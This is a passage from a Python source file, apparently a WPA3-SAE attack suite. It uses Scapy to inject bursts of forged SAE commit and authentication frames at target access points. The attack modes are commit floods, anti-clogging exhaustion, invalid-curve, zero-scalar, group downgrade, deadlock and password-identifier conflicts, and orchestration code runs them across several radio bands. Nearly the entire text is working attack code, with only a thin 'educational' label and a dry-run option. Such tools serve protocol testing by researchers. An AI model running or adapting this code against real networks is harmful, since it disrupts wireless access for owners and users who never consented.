                    if known_macs else [get_unicast_rand_mac() for _ in range(ANTI_CLOGGING_THRESHOLD)]
                )
                for m in macs:
                    packets.append(make_commit(m, gid=active_group))
                packets *= (BURST_SIZE // max(1, len(macs)))

            elif attack_type == "deadlock":
                mac = get_unicast_rand_mac()
                packets.append(make_commit(mac, gid=active_group))
                s_len, e_len = SAE_GROUP_LENGTHS[active_group]
                inv_s = b'\x01' + b'\x00' * (s_len - 1)
                inv_f = b'\x01' + b'\x00' * (e_len - 1)
                for _ in range(BURST_SIZE - 1):
                    packets.append(make_commit(mac, gid=active_group, s_bytes=inv_s, f_bytes=inv_f))

            elif attack_type == "zero_scalar":
                s_len = SAE_GROUP_LENGTHS[active_group][0]
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group, s_bytes=b'\x00' * s_len))

            elif attack_type == "invalid_curve":
                e_len = SAE_GROUP_LENGTHS[active_group][1]
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group, f_bytes=b'\x00' * e_len))

            elif attack_type == "downgrade":
                for g in [22, 23]:
                    s_len, e_len = SAE_GROUP_LENGTHS[g]
                    for _ in range(BURST_SIZE // 2):
                        packets.append(
                            make_commit(get_unicast_rand_mac(), gid=g, s_bytes=os.urandom(s_len), f_bytes=os.urandom(e_len))
                        )

            elif attack_type == "open_auth":
                for _ in range(BURST_SIZE):
                    packets.append(
                        RadioTap() /
                        Dot11(type=0, subtype=11, addr1=bssid, addr2=get_unicast_rand_mac(), addr3=bssid) /
                        Dot11Auth(algo=0, seqnum=1, status=0)
                    )

            elif attack_type == "unknown_pw_id":
                macs = known_macs if known_macs else [get_unicast_rand_mac() for _ in range(ANTI_CLOGGING_THRESHOLD)]
                for m in macs:
                    s, f = get_sae_pair(active_group)
                    unk_id = f"malicious_{random.randint(1000, 9999)}"
                    packets.append(make_commit(m, gid=active_group, s_bytes=s, f_bytes=f, pw_id=unk_id))
                packets *= max(1, BURST_SIZE // max(1, len(macs)))

            elif attack_type == "simultaneous_pw_id_conflict":
                mac = get_unicast_rand_mac()
                pw_id_a = f"profile_{random.randint(1, 9)}"
                pw_id_b = f"profile_{random.randint(10, 19)}"
                for _ in range(BURST_SIZE // 2):
                    s, f = get_sae_pair(active_group)
                    packets.append(make_commit(mac, gid=active_group, s_bytes=s, f_bytes=f, pw_id=pw_id_a))
                    packets.append(make_commit(mac, gid=active_group, s_bytes=s, f_bytes=f, pw_id=pw_id_b))

            elif attack_type == "group_mismatch_tiebreaker_deadlock":
                attacker_mac = get_greater_mac(bssid)
                mismatch_group = 20 if active_group == 19 else 19
                s_len, e_len = SAE_GROUP_LENGTHS[mismatch_group]
                inv_s, inv_f = b'\x00' * s_len, b'\x00' * e_len
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(attacker_mac, gid=mismatch_group, s_bytes=inv_s, f_bytes=inv_f))

            elif attack_type == "threshold_boundary":
                macs = [get_unicast_rand_mac() for _ in range(ANTI_CLOGGING_THRESHOLD)]
                for m in macs:
                    packets.append(make_commit(m, gid=active_group))

            elif attack_type == "silent_discard":
                res = {'accepted': 0, 'rejected': 0, 'other': 0}
                lock_obj = Lock()
                sniff_thread = Thread(target=sniff, kwargs={
                    'iface': interface,
                    'prn': _silent_discard_callback(bssid, res, lock_obj),
                    'timeout': 3,
                    'store': False,
                    'lfilter': lambda p: p.haslayer(Dot11Auth) and p.addr2 and p.addr2.lower() == bssid_lower
                })
                sniff_thread.start()
                time.sleep(0.05)

                s_len = SAE_GROUP_LENGTHS[active_group][0]
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group, s_bytes=b'\x00' * s_len))

                sock = send_burst_scientific(packets, sock, interface, counter, dry_run)
                packets = []
                sniff_thread.join()

                logger.info(
                    f"[SILENT_DISCARD] AP Response Summary: "
                    f"Accepted={res['accepted']} | Rejected={res['rejected']} | Other={res['other']}"
                )
                if res['accepted'] > 0:
                    logger.warning("[SILENT_DISCARD] CRITICAL: AP accepted invalid scalar=0!")

            else:
                logger.warning(f"[VULN] Unknown type: {attack_type}. Fallback to commit_flood.")
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group))

            if packets:
                sock = send_burst_scientific(packets, sock, interface, counter, dry_run)
                burst_count += 1
                dt = time.time() - t0

                # Every 7 bursts are displayed
                LOG_EVERY_N_BURSTS = 7
                if burst_count % LOG_EVERY_N_BURSTS == 0:
                    logger.info(
                        f"[BURST] Interface: {interface} | Band: {band} | Channel: {current_channel} | "
                        f"Vulnerability: {attack_type.upper()} | Active Group: {active_group} | "
                        f"Pairs: {valid_pairs_count} | Burst: #{burst_count} | Duration: {dt:.3f}s"
                    )

                rate_delay = 1.0 / (PACKETS_PER_SECOND_LIMIT / BURST_SIZE)
                time.sleep(max(LOG_DELAY_BETWEEN_BURSTS, rate_delay))

    except KeyboardInterrupt:
        logger.info(f"[STOP] Interface: {interface} interrupted")
    except Exception as e:
        logger.error(f"[CRASH] Interface: {interface} | Error: {e}")
    finally:
        close_l2_socket(sock)
        logger.info(f"[STOP] {interface} worker exited cleanly")


# ==============================================================================
# ERRATA COVERAGE & LOGGING
# ==============================================================================
ERRATA_MAP = {
    "reflection_attack": ["#23 Replay/Reflection guard (cL≠cR)"],
    "deadlock": ["#16 Del-event after UNKNOWN_PASSWORD_IDENTIFIER", "#17 Silent discard + Del on validation fail"],
    "unknown_pw_id": ["#1 Mesh PW-ID restriction", "#16 Del-event after UNKNOWN_PASSWORD_IDENTIFIER"],
    "downgrade": ["#19 Group negotiation Fail-event & MAC logic"],
    "memory_exhaustion": ["#5 Anti-clogging >= threshold"],
    "simultaneous_pw_id_conflict": ["#A Password Identifier Handling restrictions"],
    "group_mismatch_tiebreaker_deadlock": ["#M Group Mismatch Error Handling"],
    "threshold_boundary": ["#C Anti-Clogging Threshold operators"],
    "silent_discard": ["#K Silent Discard on Commit Validation Failure"]
}


def log_attack_meta(attack: str, band: str, ch: str, iface: str, dry: bool):
    """Writes vulnerability metadata to a JSON-lines log file for research documentation."""
    meta = {
        "timestamp": datetime.now().isoformat(),
        "vulnerability": attack,
        "band": band,
        "channel": ch,
        "interface": iface,
        "dry_run": dry,
        "errata_mitigations": ERRATA_MAP.get(attack, ["N/A"])
    }
    try:
        with open("/tmp/sae_vuln_log.jsonl", "a", encoding="utf-8") as f:
            f.write(json.dumps(meta) + "\n")
    except Exception as e:
        logger.warning(f"[LOG] Could not write metadata log: {e}")


# ==============================================================================
# GRACEFUL SHUTDOWN HANDLER
# ==============================================================================
def graceful_shutdown(sig, frame):
    if not SHUTDOWN_FLAG.value:
        logger.info("[SIGNAL] Shutdown requested. Stopping all processes...")
        SHUTDOWN_FLAG.value = True


def cleanup(procs, scanner):
    SHUTDOWN_FLAG.value = True
    for iface, p in procs.items():
        try:
            if p is not None and hasattr(p, 'is_alive') and p.is_alive():
                p.terminate()
                p.join(timeout=2)
                if p.is_alive():
                    p.kill()
        except (AttributeError, ValueError, OSError) as e:
            logger.warning(f"[CLEANUP] Error stopping {iface}: {e}")
    if scanner is not None:
        try:
            if hasattr(scanner, 'is_alive') and scanner.is_alive():
                scanner.terminate()
                scanner.join(timeout=2)
                if scanner.is_alive():
                    scanner.kill()
        except (AttributeError, ValueError, OSError) as e:
            logger.warning(f"[CLEANUP] Error stopping scanner: {e}")


def main():
    valid_attacks = [
        "commit_flood", "reflection_attack", "memory_exhaustion", "deadlock", 
        "zero_scalar", "invalid_curve", "downgrade", "open_auth", "unknown_pw_id",
        "simultaneous_pw_id_conflict", "group_mismatch_tiebreaker_deadlock",
        "threshold_boundary", "silent_discard"
    ]

    signal.signal(signal.SIGTERM, graceful_shutdown)
    signal.signal(signal.SIGINT, graceful_shutdown)

    parser = argparse.ArgumentParser(
        description="WPA3-SAE Formal Vulnerability Suite (Educational/Research Edition)",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog=ENCYCLOPEDIA_TEXT
    )
    parser.add_argument("--dry-run", action="store_true", help="Construct packets but DO NOT send")
    parser.add_argument("--attack", "--vulnerability", type=str, choices=valid_attacks, help="Override vulnerability type for all given interfaces")
    parser.add_argument("--interfaces", type=str, help="Comma-separated list of interfaces (e.g. wlan10mon,wlan1mon)")
    parser.add_argument("--band", type=str, help="Comma-separated list of bands mapping to interfaces (e.g. 5GHz,2.4GHz,6GHz)")
    parser.add_argument("--sae-file", type=str, help="Optional path to JSON file containing extracted SAE scalars/finites")
    args = parser.parse_args()
    dry_run = args.dry_run

    if os.geteuid() != 0 and not dry_run:
        sys.exit("Root required (sudo). Use --dry-run for unprivileged testing.")

    sae_file = os.path.abspath(args.sae_file) if args.sae_file else None
    if sae_file:
        load_sae_file(sae_file)

    logger.info(
        "[MODE] DRY-RUN: Packets constructed but NOT transmitted."
        if dry_run else "[MODE] EXECUTE: Packets WILL be transmitted!"
    )

    global ADAPTER_CONFIGURATION
    # === OVERRIDE LOGIC ===
    if args.interfaces or args.band:
        if not (args.interfaces and args.band):
            sys.exit("Error: To override adapters, BOTH --interfaces and --band must be provided.")
        ifaces = [i.strip() for i in args.interfaces.split(',')]
        bands = [b.strip() for b in args.band.split(',')]
        if len(ifaces) != len(bands):
            sys.exit("Error: The number of --interfaces must exactly match the number of --band arguments.")
        if not args.attack:
            sys.exit("Error: Please specify a vulnerability type (--attack/--vulnerability) when overriding interfaces.")
        
        # Build new configuration to replace defaults
        ADAPTER_CONFIGURATION = {}
        for i in range(len(ifaces)):
            ADAPTER_CONFIGURATION[ifaces[i]] = {"band": bands[i], "attack": args.attack}
    elif args.attack:
        # User only specified a vulnerability, override the default vulnerability for all pre-configured interfaces
        for iface in ADAPTER_CONFIGURATION:
            ADAPTER_CONFIGURATION[iface]['attack'] = args.attack

    shared = Manager().dict({
        '2.4GHz': MANUAL_CHANNEL_2_4GHZ,
        '5GHz': MANUAL_CHANNEL_5GHZ,
        '6GHz': MANUAL_CHANNEL_6GHZ
    })
    lock = Lock()
    has_6ghz_adapter = any(cfg['band'] == '6GHz' for cfg in ADAPTER_CONFIGURATION.values())
    scanner_proc = None
    if SCANNER_INTERFACE:
        scanner_proc = Process(
            target=scanner_process,
            args=(
                SCANNER_INTERFACE, SCANNER_INTERVAL, SCANNER_DURATION,
                shared, lock, TARGET_BSSID_5GHZ, TARGET_BSSID_2_4GHZ, TARGET_BSSID_6GHZ,
                has_6ghz_adapter
            ),
            daemon=True
        )
        scanner_proc.start()
        time.sleep(2)

    procs, counters = {}, {i: Value('L', 0) for i in ADAPTER_CONFIGURATION}
    try:
        while True:
            if SHUTDOWN_FLAG.value:
                logger.info("[ORCHESTRATOR] External stop command received. Exiting main loop...")
                break

            for iface, cfg in ADAPTER_CONFIGURATION.items():
                if SHUTDOWN_FLAG.value:
                    break
                band, attack = cfg['band'], cfg['attack']

                with lock:
                    ch = shared.get(band)
                    if not ch:
                        if band == '6GHz':
                            ch = MANUAL_CHANNEL_6GHZ
                        elif band == '5GHz':
                            ch = MANUAL_CHANNEL_5GHZ
                        else:
                            ch = MANUAL_CHANNEL_2_4GHZ

                if not ch:
                    logger.info(f"[WAIT] {iface}: Waiting for scanner to find {band} AP channel...")
                    time.sleep(3)
                    continue
                # ===================================

                try:
                    proc_alive = procs.get(iface) is not None and procs[iface].is_alive()
                except (AttributeError, ValueError):
                    proc_alive = False

                if not proc_alive:
                    _, _, _, target_b = get_band_dicts(band)
                    if not target_b:
                        logger.error(f"[CONFIG] {iface}: Target BSSID for {band} is empty. Skipping {iface}.")
                        time.sleep(3)
                        continue
                    if band == "6GHz" and not check_interface_6ghz_support(iface):
                        logger.warning(f"[HW] {iface} does not report 6 GHz channels; injection may fail.")

                    validate_sae_data(band)
                    log_attack_meta(attack, band, ch, iface, dry_run)
                    p = Process(
                        target=run_attacker_process,
                        args=(iface, target_b, ch, band, attack, counters[iface], shared),
                        kwargs={'dry_run': dry_run, 'sae_filepath': sae_file},
                        daemon=True
                    )
                    procs[iface] = p
                    p.start()
                    logger.info(f"[ORCHESTRATOR] Interface: {iface} | Band: {band} | Channel: {ch} | Vulnerability: {attack.upper()}")
                    time.sleep(LOG_DELAY_BETWEEN_ATTACKS)
            time.sleep(1)
    except KeyboardInterrupt:
        logger.info("[INFO] Ctrl+C detected. Shutting down gracefully...")
    finally:
        cleanup(procs, scanner_proc)
        total_sent = sum(c.value for c in counters.values())
        logger.info(f"[DONE] Shutdown complete. Total packets transmitted: {total_sent}")


if __name__ == "__main__":
    main()
